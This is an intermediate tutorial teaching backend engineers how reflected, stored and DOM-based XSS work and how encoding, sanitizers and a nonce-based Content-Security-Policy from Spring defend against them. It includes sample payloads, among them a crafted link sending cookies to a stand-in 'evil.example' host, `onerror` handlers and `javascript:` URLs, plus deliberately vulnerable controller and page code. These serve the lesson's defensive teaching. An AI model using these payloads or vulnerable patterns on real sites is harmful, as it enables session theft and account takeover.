---
summary: Cross-Site Scripting lets an attacker run their JavaScript inside your site, in your users' browsers, with your users' privileges. You will learn the three ways it happens, why output encoding must match the context where data lands, how frameworks and sanitizers help and where they stop, and how a Content-Security-Policy limits the damage when a bug slips through.
difficulty: intermediate
minutes: 60
objectives:
  - Explain how reflected, stored and DOM-based XSS differ in source, sink and blast radius
  - Apply context-aware encoding for HTML text, attributes, URLs and JavaScript, and choose between encoding and sanitization
  - Identify the escape hatches in Thymeleaf and React that reintroduce XSS
  - Design and roll out a nonce-based Content-Security-Policy from a Spring backend
  - Evaluate why HttpOnly cookies and CSP limit impact but do not replace encoding
---

## Introduction

A browser trusts the code a website sends. Script loaded from `https://shop.example` can read the page, call `https://shop.example`'s APIs with the user's cookies, change what the user sees, and record what they type. That trust is the foundation of the web's security model, the **same-origin policy**: code from one origin can freely act within that origin and is restricted from touching others.

**Cross-Site Scripting (XSS)** breaks that model from the inside. If an attacker can get *their* JavaScript to run as part of your page, the browser cannot tell it apart from yours. It runs with your origin's privileges in the victim's session. It can call your API to change the victim's email address and then reset the password, read tokens stored in `localStorage`, show a fake login form on your real domain, or quietly exfiltrate everything the victim views. The name is historical — early attacks loaded script across sites — but the essence is **code injection into a web page**.

XSS happens whenever untrusted data is placed into a page in a way that lets the browser interpret it as markup or code instead of text. Backend engineers sometimes assume it is a frontend problem; it is not. Server-rendered templates, error pages, JSON fed into a frontend, file uploads served from your domain, and the security headers your server sends are all backend decisions. This lesson covers how XSS happens, the three classic types, the defence that actually works (context-aware encoding, plus sanitization for rich text), and **Content-Security-Policy**, the browser feature that contains the damage when a bug gets through.

## Before you start

- **Same-origin policy** — what an origin is and why scripts on one origin can act within it. See [[c4-same-origin-policy]] or [[b3-same-origin]].
- **Cookies and HttpOnly** — why a script cannot read some cookies. See [[c9-cookie-flags]].
- **HTML basics** — elements, attributes, and that `<script>` and event-handler attributes such as `onerror` run code.
- **Spring Security headers** — for the CSP section. See [[c9-security-headers]] and [[c9-spring-security]].

## The intuition

Imagine a newspaper that prints readers' letters. A letter arrives reading: "Great article. *Editor: stop the presses and print the following on the front page…*". A sensible typesetter treats the whole letter as a quotation — every word printed exactly as written, inside quotation marks. A careless one reads the instruction and follows it. The letter has crossed from **data** (something to display) into **instructions** (something to act on).

The browser is the typesetter, and it is careless by design: it follows every instruction in the HTML it receives. When your server builds HTML by gluing strings together, a user-supplied string containing `<script>` or `onerror=` crosses from data into instructions. **Encoding** is the quotation marks: it rewrites characters such as `<` as `&lt;` so the browser displays them instead of acting on them.

The analogy breaks in one useful way: a page has many different "languages" — HTML text, attribute values, URLs, JavaScript strings, CSS — and each has different special characters. Quotation marks that make a string safe in one place can be meaningless in another. That is why encoding must be **context-aware**.

## Anatomy of an XSS bug

Every XSS bug has two ends. A **source** is where attacker-controlled data enters: a query parameter, a form field saved to the database, a URL fragment, a filename, an HTTP header, a third-party API response. A **sink** is where that data is turned into page content in an executable way: string concatenation into HTML on the server, `th:utext` in Thymeleaf, `innerHTML` or `document.write` in the browser, `dangerouslySetInnerHTML` in React, an `href` attribute, an inline `<script>` block.

The three classic types differ in where the source is and where the sink runs:

| Type | Source | Sink runs in | Who is hit |
|---|---|---|---|
| Reflected | The current request (URL, form) | Server-rendered response | Whoever opens the crafted link |
| Stored | Data saved earlier (database, files) | Server or client rendering | Everyone who views the data |
| DOM-based | Browser-side data (URL fragment, `postMessage`, storage) | Client JavaScript | Whoever opens the crafted link or page |

A small Java program shows the core mechanic: the same string is harmless or dangerous depending on whether it is encoded before entering HTML, and HTML encoding is the wrong tool for a URL.

```java title="Escaping.java"
public class Escaping {
    // HTML text/attribute escaping, as Thymeleaf th:text or React text nodes do.
    static String html(String s) {
        StringBuilder out = new StringBuilder();
        for (char c : s.toCharArray()) {
            switch (c) {
                case '<' -> out.append("&lt;");
                case '>' -> out.append("&gt;");
                case '&' -> out.append("&amp;");
                case '"' -> out.append("&quot;");
                case '\'' -> out.append("&#39;");
                default -> out.append(c);
            }
        }
        return out.toString();
    }

    public static void main(String[] args) {
        String name = "<img src=x onerror=alert(1)>";
        System.out.println("unsafe body: <p>Hello " + name + "</p>");
        System.out.println("safe body:   <p>Hello " + html(name) + "</p>");

        String attr = "x\" onmouseover=\"alert(1)";
        System.out.println("attribute: <input value=\"" + html(attr) + "\">");

        // HTML escaping is the wrong tool for a URL attribute.
        String link = "javascript:alert(1)";
        System.out.println("href:      <a href=\"" + html(link) + "\">site</a>");
        boolean allowed = link.startsWith("https://") || link.startsWith("http://");
        System.out.println("scheme allowed? " + allowed);
    }
}
```

```output
unsafe body: <p>Hello <img src=x onerror=alert(1)></p>
safe body:   <p>Hello &lt;img src=x onerror=alert(1)&gt;</p>
attribute: <input value="x&quot; onmouseover=&quot;alert(1)">
href:      <a href="javascript:alert(1)">site</a>
scheme allowed? false
```

The first line, sent to a browser, creates an `<img>` whose broken `src` fires `onerror` and runs the attacker's code; no `<script>` tag was needed. The second line displays the literal text. The third shows encoding keeping an attacker's quote from closing the attribute — without it, the value would end early and `onmouseover` would become a new attribute. The fourth is the trap: the URL contains no special HTML characters, so encoding leaves it unchanged, and clicking the link runs `alert(1)`. A URL needs a different check — an allowlist of schemes. (These lines were printed by Java, not rendered in a browser here; the browser behaviour described follows the HTML specification.)

## Reflected XSS {#c9-reflected-xss}

**Reflected XSS** happens when an application takes data from the current request — usually a URL query parameter or form field — and includes it in the immediate response without proper encoding. The malicious script is not stored anywhere; it travels inside the request and is "reflected" back by the server into the page. The attacker's job is to get a victim to send that request, typically by tricking them into clicking a link.

### How an attack plays out

A search page shows "Results for *query*". A Spring controller builds the HTML by concatenation:

```java title="SearchController.java (vulnerable)"
@GetMapping(value = "/search", produces = "text/html")
@ResponseBody
String search(@RequestParam String q) {
    return "<h1>Results for " + q + "</h1>";   // q is inserted as raw HTML
}
```

The attacker crafts a link:

```text
https://shop.example/search?q=<script>fetch('https://evil.example/c?d='+document.cookie)</script>
```

(URL-encoded in practice, and often shortened or hidden behind a redirect so it looks harmless.) They send it in a phishing email, a chat message, or a forum post. The victim, already logged in to `shop.example`, clicks it. Their browser requests the page, the server echoes the script into the HTML, and the browser runs it — on `shop.example`, with the victim's session. If the session cookie is not `HttpOnly`, the script sends it to the attacker.

```mermaid title="Reflected XSS"
sequenceDiagram
  participant A as Attacker
  participant V as Victim browser
  participant S as shop.example
  A->>V: crafted link with script in ?q=
  V->>S: GET /search?q=<script>...
  S-->>V: HTML with the script echoed
  V->>V: runs script as shop.example
  V->>A: stolen data or actions
```

### Where reflections hide

Search pages are the textbook case, but the reflections that reach production are usually less obvious: an error page that says "No product named *X*", a login page that pre-fills the username from a parameter, a `redirect` or `returnUrl` parameter written into a link or a meta refresh, a debug message including a request header, or a 404 page that prints the requested path. Every place the response contains anything from the request is a candidate.

### The fix

Encode on output, using the templating engine's default behaviour rather than string concatenation. With Thymeleaf:

```html title="search.html"
<h1>Results for <span th:text="${q}">query</span></h1>
```

`th:text` HTML-escapes the value, so `<script>` is displayed as text. Returning a JSON response with `Content-Type: application/json` rather than HTML also prevents the browser from rendering it as a page, which is why APIs that return JSON are not directly vulnerable to reflection — the risk moves to whatever frontend code renders that JSON.

Input validation helps as a second layer — a product search does not need angle brackets, and a `returnUrl` should be validated against a list of allowed paths — but it is not the defence. Data that is legitimately allowed to contain `<` and `"` (a comment, a company name like `Smith & "Sons"`) still has to be displayed safely. Browsers once shipped "XSS auditors" that tried to detect reflected script; they were removed (Chrome removed its auditor in version 78) because they were bypassable and could be abused. Do not rely on the `X-XSS-Protection` header; Spring Security 6 sends `X-XSS-Protection: 0` by default to disable any legacy filter.

## Stored XSS {#c9-stored-xss}

**Stored XSS** (also called persistent XSS) happens when attacker-supplied content is saved by the application — in a database, a file store, a cache, a log viewer — and later included in pages shown to other users without proper encoding. The attacker submits the payload once; every user who views the content runs it. No crafted link is needed and the victims are often the most privileged users of the system.

### Why it is usually the most severe

Consider a support-ticket system. A customer writes a ticket whose subject is `<img src=x onerror="fetch('/api/admin/users',{method:'POST',body:...})">`. The customer's own view might even escape it correctly, but the internal admin dashboard, built by a different team, renders ticket subjects with an unescaped template. The first support agent who opens the queue runs the script with *their* privileges — admin APIs, customer data, everything. This pattern, sometimes called "blind XSS" because the attacker never sees the vulnerable page, is common precisely because internal tools get less security review.

Stored XSS can also spread. The 2005 Samy worm on MySpace stored a script on the attacker's profile that, when viewed, added the viewer as a friend and copied itself to the viewer's profile; it reached over a million profiles in about a day. Any feature where users see each other's content — comments, profiles, chat, product reviews, file names, display names — is a potential path.

### Sources people forget

Free-text fields are obvious. Less obvious are: display names and usernames rendered in notifications and emails; filenames of uploads; image metadata; data imported from CSV files or partner APIs; values written to logs and later viewed in a web log console; and uploaded files themselves. An uploaded `.html` or `.svg` file served from your own domain with its real content type is a stored XSS: SVG can contain `<script>`. Serve user uploads from a separate domain, force `Content-Disposition: attachment` for types you do not need to display inline, and send `X-Content-Type-Options: nosniff` (Spring Security does by default) so browsers do not guess a dangerous type.

### Encode on output, not on input

A tempting fix is to HTML-escape everything when it is saved. It goes wrong in three ways. The same data is later used in contexts where HTML escaping is wrong (a JSON API, a CSV export, a JavaScript string, an email subject), producing visible `&lt;` garbage or, worse, double-escaping bugs. Data that entered before the fix, or through another path (an import job, an admin tool), is not escaped. And a team that believes the database is "clean" stops escaping on output. Store data as the user typed it; **encode at the moment it is placed into a specific output context**. The exception is rich HTML that users are allowed to author, which must be *sanitized*, covered next.

## Context-Aware Escaping & Framework Sanitization {#c9-context-escaping}

**Context-aware escaping** (or output encoding) means transforming untrusted data according to the rules of the exact place in the page where it will be inserted, so the browser treats it as data in that context. **Sanitization** is different: it parses HTML and removes everything not on an allowlist, used when users are permitted to submit some markup (bold, links) and you must keep the safe parts. Most XSS defence is choosing the right one of these, applying it in the right place, and letting your framework do it automatically.

### The contexts

A single page contains several parsers, and each needs its own encoding:

| Context | Example | What to do |
|---|---|---|
| HTML text | `<p>DATA</p>` | HTML-escape `< > & " '` |
| Quoted attribute | `<input value="DATA">` | HTML-escape, and always quote attributes |
| URL in `href`/`src` | `<a href="DATA">` | Allowlist schemes (`https:`, `mailto:`); percent-encode parameters with `URLEncoder` |
| JavaScript string | `<script>let n = 'DATA'</script>` | Avoid; if unavoidable, JavaScript-escape (`\x3c`, ` `) — or serialize as JSON safely |
| Event handler | `<div onclick="f('DATA')">` | Avoid entirely |
| CSS | `<div style="color: DATA">` | Avoid, or strictly validate |

Two rows deserve explanation. In the **URL** row, as `Escaping.java` showed, `javascript:alert(1)` contains no characters HTML-escaping touches; only a scheme check stops it. In the **JavaScript** row, HTML escaping is insufficient because the HTML parser decodes entities before the JavaScript engine sees them in attribute handlers, and inside a `<script>` block a string containing `</script>` ends the block regardless of JavaScript quoting. The safest pattern for passing server data to scripts is not to build JavaScript at all: put the data in a `data-` attribute (HTML-escaped) or a `<script type="application/json">` block, and read it with `JSON.parse`.

### Frameworks escape by default — learn their escape hatches

Modern templating engines and UI frameworks escape HTML text and attributes automatically. Your job is mostly to avoid the deliberate exceptions:

| Framework | Safe default | Escape hatch that disables escaping |
|---|---|---|
| Thymeleaf | `th:text`, `th:value`, `[[${x}]]` | `th:utext`, `[(${x})]` |
| JSP/JSTL | `<c:out value="${x}"/>` | Bare `${x}` in JSP output |
| React | `{value}` in JSX | `dangerouslySetInnerHTML`, `href={userUrl}` without a scheme check |
| Angular | `{{ value }}` | `bypassSecurityTrustHtml` |

React deserves a specific note. JSX text and attribute values are escaped, so `<p>{comment}</p>` is safe. But React does not validate URL schemes in all versions: `<a href={user.website}>` with `javascript:...` is a known hole; recent React versions warn about or block `javascript:` URLs, but do not rely on version behaviour — validate the scheme. And `dangerouslySetInnerHTML` is exactly what its name says.

### Sanitization for rich text

When users may submit formatting — a comment editor with bold and links, a CMS — escaping would display the tags as text, so you must allow some HTML. The only reliable approach is an **allowlist sanitizer** that parses the HTML into a tree and rebuilds it with only permitted elements and attributes. On the JVM, the **OWASP Java HTML Sanitizer** is the standard:

```java title="Sanitizing rich text (fragment)"
PolicyFactory policy = Sanitizers.FORMATTING.and(Sanitizers.LINKS);
String safe = policy.sanitize(userHtml);
// "<b>hi</b><img src=x onerror=alert(1)>"  becomes  "<b>hi</b>"
```

This fragment needs the `owasp-java-html-sanitizer` dependency. `FORMATTING` keeps tags such as `<b>` and `<i>`; `LINKS` keeps `<a href>` with safe schemes. Everything else — `<img>` here, `<script>`, event-handler attributes, `style` — is removed. In the browser, **DOMPurify** plays the same role. Never write a sanitizer with regular expressions or a blocklist that strips `<script>`: HTML parsing has enough quirks (`<scr<script>ipt>`, `<svg onload=…>`, mixed case, entities, malformed nesting) that blocklists are reliably bypassed. An alternative design is to accept Markdown and render it with a library configured to disallow raw HTML.

Sanitize when the content is *rendered* (or both on save and on render) so a policy improvement protects old data too.

> [!MISTAKE] "We validate input, so we don't need encoding"
> Validation rejects obviously wrong data (an email without `@`); it cannot decide which characters are dangerous, because that depends on where the data will appear later. `O'Brien` is a valid name and breaks a single-quoted JavaScript string. Validate for business rules; encode for output.

## DOM-based XSS {#c9-dom-xss}

**DOM-based XSS** is XSS that happens entirely in client-side JavaScript: the page's own script reads attacker-controllable data (a source such as `location.hash`, `location.search`, `document.referrer`, `window.name`, a `postMessage` event, or `localStorage`) and writes it into a dangerous **sink** such as `innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout` with a string, or an element's `href`/`src`. The server may never see the payload — data after `#` in a URL is not sent in the HTTP request — so server-side encoding and server logs cannot catch it.

### A typical bug

```html title="welcome.html (vulnerable)"
<div id="greeting"></div>
<script>
  // Shows "Welcome back, Ann" for links like /welcome#Ann
  const name = decodeURIComponent(location.hash.slice(1));
  document.getElementById('greeting').innerHTML = 'Welcome back, ' + name;
</script>
```

The link `https://shop.example/welcome#<img src=x onerror=alert(document.domain)>` runs the attacker's code. Note that `innerHTML` does not execute `<script>` elements it inserts — the HTML specification marks them as not to be run — which leads some developers to believe `innerHTML` is safe. Event-handler attributes on inserted elements, such as `onerror` on an `<img>`, do run. (Browser behaviour here is from the HTML specification and was not run for this lesson.)

The fix is to use a sink that treats data as text:

```html title="welcome.html (fixed)"
<script>
  const name = decodeURIComponent(location.hash.slice(1));
  document.getElementById('greeting').textContent = 'Welcome back, ' + name;
</script>
```

`textContent` (and `createTextNode`, `setAttribute` for non-URL attributes, `element.value`) never parse HTML.

### Sinks to search for

| Dangerous sink | Safer alternative |
|---|---|
| `el.innerHTML = data`, `outerHTML`, `insertAdjacentHTML` | `el.textContent = data`, or build elements with `createElement` |
| `document.write(data)` | DOM APIs |
| `eval(data)`, `new Function(data)`, `setTimeout("code")` | Pass functions, parse data with `JSON.parse` |
| `a.href = data`, `location = data` | Parse with `new URL(data)` and check `protocol` is `https:` |
| jQuery `$(data)`, `.html(data)` | `.text(data)` |
| React `dangerouslySetInnerHTML` | Render as JSX text, or sanitize with DOMPurify first |

Single-page applications shift much rendering to the client, so DOM XSS is now a large share of real XSS findings. Data from your own API is a source too: a stored comment fetched as JSON and inserted with `innerHTML` is a stored XSS delivered through the DOM. Lint rules that flag these sinks (for example ESLint plugins for React and for no-unsanitized DOM methods) catch many bugs at review time.

**Trusted Types** is a browser feature, enforced with the CSP directive `require-trusted-types-for 'script'`, that makes dangerous sinks such as `innerHTML` reject plain strings and accept only values created by a registered policy (typically a sanitizer). It turns every DOM sink into a reviewed code path. It is supported in Chromium-based browsers; other browsers ignore it, so it is an additional layer, not a replacement.

## Content-Security-Policy {#c9-csp}

**Content-Security-Policy (CSP)** is an HTTP response header that tells the browser which sources of script, style, images, frames and other resources a page may use, and whether inline script may run. If an attacker manages to inject `<script>` or an `onerror` handler despite your encoding, a strict CSP stops the browser from executing it. CSP does not fix XSS bugs; it is **defense in depth** that limits their impact, and it is the most effective second layer available. It is specified by the W3C (CSP Level 3) and supported by all current major browsers.

### How a policy reads

A policy is a list of **directives**, each naming a resource type and its allowed sources:

```text
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
```

`default-src 'self'` is the fallback: resources load only from the page's own origin. `script-src 'self'` allows script files from the origin and — crucially — **blocks inline script**: `<script>…</script>` blocks, `onclick=` attributes and `javascript:` URLs. `object-src 'none'` blocks plugins, `base-uri 'none'` stops an injected `<base>` tag from redirecting relative script URLs, and `frame-ancestors 'none'` forbids other sites from framing the page (replacing `X-Frame-Options` against clickjacking).

Blocking inline script is where CSP gets its power against XSS, because nearly every injection *is* inline. The source keyword **`'unsafe-inline'`** re-allows it and removes most of the protection; `'unsafe-eval'` allows `eval` and similar. A policy containing `script-src 'unsafe-inline'` looks like a CSP but stops almost nothing.

### Allowlists versus nonces

Early CSP practice listed allowed script hosts: `script-src 'self' https://cdn.example https://www.google-analytics.com`. Research at Google found such allowlists were bypassable in most deployments, because allowed hosts often serve JSONP endpoints or old library versions an attacker can abuse. The current recommendation is a **strict CSP** based on nonces or hashes:

```text
Content-Security-Policy: script-src 'nonce-r4nd0mBase64' 'strict-dynamic'; object-src 'none'; base-uri 'none'
```

A **nonce** is a random value generated fresh for every response. Your server puts it in the header and on every legitimate `<script nonce="r4nd0mBase64">` tag. The browser runs only scripts carrying the matching nonce. An attacker who injects markup cannot know the nonce for this response, so their script does not run. **`'strict-dynamic'`** lets a nonced script load further scripts (bundlers and tag managers do this) without listing their hosts. For static pages, hashes (`'sha256-…'` of the exact inline script) serve the same role without per-response generation.

```mermaid title="Nonce-based CSP"
flowchart LR
  S["Server: new random nonce per response"] --> H["Header: script-src 'nonce-abc'"]
  S --> T["Template: script nonce=abc"]
  H --> B{"Browser: script has nonce abc?"}
  T --> B
  B -->|yes| RUN["Runs"]
  B -->|"no, injected"| BLOCK["Blocked and reported"]
```

### Setting CSP from Spring

Spring Security writes the header with the `headers` DSL:

```java title="SecurityConfig.java (excerpt)"
http.headers(h -> h
    .contentSecurityPolicy(csp -> csp.policyDirectives(
        "default-src 'self'; script-src 'self'; object-src 'none'; "
        + "base-uri 'none'; frame-ancestors 'none'")));
```

For a nonce-based policy, generate a nonce per request in a small `OncePerRequestFilter` (with `SecureRandom`, at least 128 bits, base64-encoded), store it as a request attribute for templates (`<script th:attr="nonce=${cspNonce}">`), and write the header with that value. The nonce must be different on every response; a fixed nonce is no better than `'unsafe-inline'`. CSP belongs on HTML responses; on a JSON API it does little, though a restrictive `default-src 'none'` there is harmless and limits damage if a response is ever rendered as a page.

### Rolling it out safely

Turning on a strict policy in an existing application usually breaks something: an inline `onclick`, a third-party widget, an analytics snippet. Roll it out in stages:

1. Send **`Content-Security-Policy-Report-Only`** with the target policy. The browser enforces nothing but reports every violation.
2. Collect reports with the `report-to` directive (with a `Reporting-Endpoints` header) or the older `report-uri`, and fix the legitimate violations: move inline handlers into script files, add nonces.
3. When reports show only attack noise and browser extensions, switch to the enforcing header. Keep reporting on.

### What CSP does not do

CSP does not stop an attacker who injects markup without script — a fake login form styled into the page, or links to phishing sites (`form-action` limits where forms submit). It does not protect against bugs in your own trusted scripts that pass data to `eval`, unless you avoid `'unsafe-eval'`. And it protects only users whose browsers enforce it. It is the second wall; encoding is the first.

> [!TIP] HttpOnly limits one consequence, not the attack
> Marking the session cookie `HttpOnly` stops `document.cookie` from reading it, which blocks the classic cookie-theft payload. Injected script can still make requests *with* that cookie from the victim's browser, because the browser attaches it automatically. Tokens kept in `localStorage` are fully readable by any XSS; see [[c9-localstorage-xss]].

## In real systems

A backend team's XSS responsibilities are concrete: use templating engines with auto-escaping and ban the escape hatches in code review (`th:utext`, `dangerouslySetInnerHTML`) except behind a sanitizer; sanitize rich text with an allowlist library; serve user uploads from a separate origin with `nosniff` and download disposition; send a strict CSP on HTML responses, rolled out in report-only mode first, with violation reports flowing into monitoring; mark session cookies `HttpOnly`, `Secure` and `SameSite`. Frontend teams add lint rules for DOM sinks and, where supported, Trusted Types.

Security headers are often checked in CI or by scanning tools, and a spike in CSP reports after a deploy is a useful signal — either a release added an inline script or someone is probing an injection.

## Trade-offs and alternatives

Output encoding is cheap and, applied through the framework, nearly free. Its weakness is that one forgotten escape hatch reopens the hole. Sanitization allows rich content but depends on a well-maintained library and a careful policy; every allowed tag and attribute is attack surface. A strict CSP is powerful but has real costs: inline scripts must be refactored, third-party scripts may resist nonces, and server-rendered nonces complicate full-page caching because each response must differ. Plain-text-only user content, or Markdown without raw HTML, avoids sanitization entirely and is the simplest choice when the product allows it.

## Common mistakes

- **Building HTML with string concatenation** in controllers or error pages.
- **Using `th:utext` or `dangerouslySetInnerHTML`** on user data without a sanitizer.
- **Escaping once on input** and assuming the database is safe forever.
- **HTML-escaping a URL** and forgetting the `javascript:` scheme.
- **Blocklist filters** that strip `<script>` and miss `<img onerror>` or `<svg onload>`.
- **A CSP with `'unsafe-inline'`**, or a static nonce reused across responses.
- **Serving uploaded SVG or HTML from the main domain.**
- **Believing JSON APIs are immune**: the API is not the sink, but whatever renders its data may be.

## Interview perspective

**"How do you prevent XSS?"** A strong answer is layered: context-aware output encoding through an auto-escaping template engine; sanitization with an allowlist library where rich HTML is required; safe DOM APIs on the client; a strict nonce-based CSP as defense in depth; `HttpOnly` cookies to limit token theft. Name what each layer does *not* do.

**"Stored vs reflected vs DOM?"** Where the payload comes from and where it runs: reflected comes from the current request and is echoed by the server; stored is saved and served to many users; DOM-based never needs the server and lives in client JavaScript sinks. Stored usually has the largest blast radius.

**"Encoding vs sanitization?"** Encoding turns everything into text for a given context; sanitization keeps an allowlisted subset of HTML. Use encoding by default and sanitization only when users must author markup.

**"Why is a JWT in localStorage risky?"** Any XSS can read and exfiltrate it, and the attacker can then use it from anywhere until it expires. An `HttpOnly` cookie cannot be read by script, though XSS can still act within the victim's browser.

## Practice

1. Find every reflection in a small app: list each controller or template that writes request data into HTML and mark which are escaped.
2. Extend `Escaping.java` with a `safeHref` method that accepts only `http`, `https` and `mailto` URLs (parse with `java.net.URI`) and returns `#` otherwise. Test it with `JaVaScRiPt:alert(1)` and ` javascript:alert(1)` with a leading space.
3. Write a `OncePerRequestFilter` that generates a CSP nonce per request, exposes it as a request attribute, and sets a `script-src 'nonce-…' 'strict-dynamic'` header.
4. For a comment feature that allows bold, italics and links, decide where you sanitize, which library you use, and what CSP you send. Justify each choice.

```quiz
Q: A page runs `el.innerHTML = location.hash.slice(1)`. Why does the payload `#<img src=x onerror=alert(1)>` execute even though `innerHTML` does not run inserted `<script>` elements?
- [ ] Because `location.hash` is evaluated as JavaScript
- [x] Because event-handler attributes on inserted elements still fire, and the broken image triggers `onerror`
- [ ] Because the server reflects the fragment into the page
- [ ] Because `innerHTML` runs scripts in older browsers only
> The HTML specification marks scripts inserted via `innerHTML` as not to be executed, but other elements are created normally, including their event handlers. The fragment after `#` is never sent to the server, which is what makes this DOM-based rather than reflected XSS.
```

```quiz
Q: Which Content-Security-Policy most effectively blocks injected inline script while allowing your bundled scripts?
- [ ] `script-src 'self' 'unsafe-inline'`
- [ ] `script-src *`
- [x] `script-src 'nonce-<random per response>' 'strict-dynamic'; object-src 'none'; base-uri 'none'`
- [ ] `default-src 'self'` with `X-XSS-Protection: 1`
> `'unsafe-inline'` re-allows exactly what injection uses, and `*` allows any host. A per-response nonce means only scripts your server tagged run, and `'strict-dynamic'` lets them load their dependencies. `X-XSS-Protection` is obsolete; modern browsers ignore it.
```

```quiz
Q: A team HTML-escapes all user input before saving it to the database and renders it with `th:utext`. What is the main problem?
- [ ] Nothing; the data is already safe
- [x] Data used in other contexts is corrupted or unsafe, and any data that enters by another path or predates the change is rendered unescaped
- [ ] Thymeleaf escapes it a second time, so it is double-encoded
- [ ] The database cannot store `&lt;`
> Encoding belongs at output, for the specific context. Pre-escaped data shows as `&lt;` in JSON or CSV exports, is wrong for JavaScript or URL contexts, and `th:utext` trusts whatever is stored, including rows imported or written before the change. `th:utext` does not escape, so there is no double encoding.
```

## Quick revision {#quick-revision}

- XSS = attacker script runs in your origin with the victim's session. Source → sink.
- Reflected: request data echoed in response; needs a crafted link. Stored: saved data shown to others; widest impact, includes uploads and admin tools. DOM: client JS moves `location.hash`/`postMessage`/API data into `innerHTML`, `eval`, `href`; server never sees fragment.
- Encode on output, per context: HTML text/attribute escape; URLs need scheme allowlist; avoid building JS, CSS and event handlers from data; pass data via JSON or `data-` attributes.
- Frameworks escape by default: avoid `th:utext`, `[(...)]`, `dangerouslySetInnerHTML`, `bypassSecurityTrust…`; validate `href` schemes in React.
- Rich text: allowlist sanitizer (OWASP Java HTML Sanitizer, DOMPurify); never regex blocklists.
- CSP: blocks inline script unless `'unsafe-inline'`; strict CSP = per-response nonce + `'strict-dynamic'`, `object-src 'none'`, `base-uri 'none'`; roll out with Report-Only and `report-to`; `frame-ancestors` for clickjacking.
- `X-XSS-Protection` obsolete (Spring sends `0`). `HttpOnly` blocks cookie reads, not actions. Trusted Types in Chromium.

## Key takeaways {#key-takeaways}

- XSS happens whenever untrusted data reaches the browser as markup or code instead of text.
- The primary defence is encoding at output for the exact context, done automatically by your template engine or framework.
- Escape hatches, URL attributes and client-side DOM sinks are where most real XSS bugs live.
- When users must write HTML, sanitize with an allowlist library rather than filtering bad strings.
- A strict nonce-based Content-Security-Policy contains the damage of bugs that slip through, but it complements encoding rather than replacing it.
